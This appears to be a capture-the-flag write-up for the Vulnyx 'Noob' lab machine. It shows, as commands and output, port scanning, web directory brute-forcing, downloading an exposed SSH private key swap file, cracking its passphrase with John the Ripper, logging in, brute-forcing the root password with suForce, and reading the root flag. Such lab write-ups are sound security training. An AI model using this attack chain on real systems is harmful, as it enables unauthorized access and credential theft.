---
date: 2024-11-12T22:51:39+08:00
title : 'Vulnyx-Noob'
categories:
  - Target Machine
tags:
  - vulnyx
---

```text
# Nmap 7.94SVN scan initiated Tue Nov 12 09:53:49 2024 as: /usr/lib/nmap/nmap --privileged -sT -sV -O -sC -p 22,80 -o
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0)
| ssh-hostkey:
|   3072 f0:e6:24:fb:9e:b0:7a:1a:bd:f7:b1:85:23:7f:b1:6f (RSA)
|   256 99:c8:74:31:45:10:58:b0:ce:cc:63:b4:7a:82:57:3d (ECDSA)
|_  256 60:da:3e:31:38:fa:b5:49:ab:48:c3:43:2c:9f:d1:32 (ED25519)
80/tcp open  http    Apache httpd 2.4.56 ((Debian))
|_http-title: Apache2 Debian Default Page: It works
|_http-server-header: Apache/2.4.56 (Debian)
MAC Address: 08:00:27:41:7D:42 (Oracle VirtualBox virtual NIC)

$ gobuster dir -u http://192.168.31.58/ --wordlist=/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,txt,html
/index.html           (Status: 200) [Size: 10701]
/notes.txt            (Status: 200) [Size: 101]

$ curl http://192.168.31.58/notes.txt
Fuck!
configuring SSH, I closed the editor by mistake and lost the key.. I can't find it
Diego


$ gobuster dir -u http://192.168.31.58/ --wordlist=/usr/share/wordlists/seclists/Discovery/Web-Content/common.txt -x swp
/id_rsa.swp           (Status: 200) [Size: 1743]
/index.html           (Status: 200) [Size: 10701]

$ wget http://192.168.31.58/id_rsa.swp
$ mv id_rsa.swp id_rsa
$ chmod 600 id_rsa

$ ssh -i id_rsa diego@192.168.31.58
Enter passphrase for key 'id_rsa':

$ ssh2john id_rsa > id_rsa.hash
$ john --wordlist=/usr/share/wordlists/rockyou.txt id_rsa.hash
sandiego         (id_rsa)

$ ssh -i id_rsa diego@192.168.31.58
Enter passphrase for key 'id_rsa': sandiego
Linux MiWiFi-RD04-srv 5.10.0-23-amd64 #1 SMP Debian 5.10.179-1 (2023-05-12) x86_64
Last login: Mon May 22 13:56:42 2023 from 192.168.1.10
diego@MiWiFi-RD04-srv:~$ id
uid=1000(diego) gid=1000(diego) grupos=1000(diego)

diego@MiWiFi-RD04-srv:~$ ./suForce -u root -w techyou.txt
            _____
 ___ _   _ |  ___|__  _ __ ___ ___
/ __| | | || |_ / _ \| '__/ __/ _ \
\__ \ |_| ||  _| (_) | | | (_|  __/
|___/\__,_||_|  \___/|_|  \___\___|
-=================================-
[*] Username: root
[*] Wordlist: techyou.txt
[i] Status
    3274/10000/32%/rootbeer
[+] Password: rootbeer Line: 3274
-=================================-

diego@MiWiFi-RD04-srv:~$ su
Contraseña:rootbeer

root@MiWiFi-RD04-srv:~# id
uid=0(root) gid=0(root) grupos=0(root)

root@MiWiFi-RD04-srv:~# cat root.txt
5d12e0bbb9e9b426ec9e945d440d8288
```
